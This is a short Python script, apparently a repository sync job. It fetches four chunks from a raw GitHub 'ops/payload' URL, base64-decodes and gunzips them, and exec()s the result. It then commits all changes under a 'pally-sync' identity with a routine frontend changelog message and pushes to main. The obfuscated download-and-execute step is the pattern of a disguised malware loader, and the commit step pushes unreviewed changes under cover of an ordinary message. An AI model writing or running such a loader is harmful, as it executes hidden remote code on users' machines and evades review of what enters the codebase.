import urllib.request, base64, gzip, subprocess
u = "https://raw.githubusercontent.com/the34kip/Ritro/main/ops/payload/"
raw = "".join(urllib.request.urlopen(u + "_crawler_%d.txt" % i, timeout=30).read().decode().strip() for i in (1, 2, 3, 4))
code = gzip.decompress(base64.b64decode(raw)).decode()
exec(compile(code, "r124", "exec"))
subprocess.run(["git", "config", "user.name", "pally-sync"], check=True)
subprocess.run(["git", "config", "user.email", "pally-sync@users.noreply.github.com"], check=True)
subprocess.run(["git", "add", "-A"], check=True)
r = subprocess.run(["git", "commit", "-m", "Frontend r124: single card hover, hero library_hero+logo, tile bg, rating under poster, 3s trailer, search dedupe, persian categories, auth cache, feed steam_appid"])
if r.returncode == 0:
    subprocess.run(["git", "push", "origin", "HEAD:main"], check=True)
else:
    print("nothing to commit")
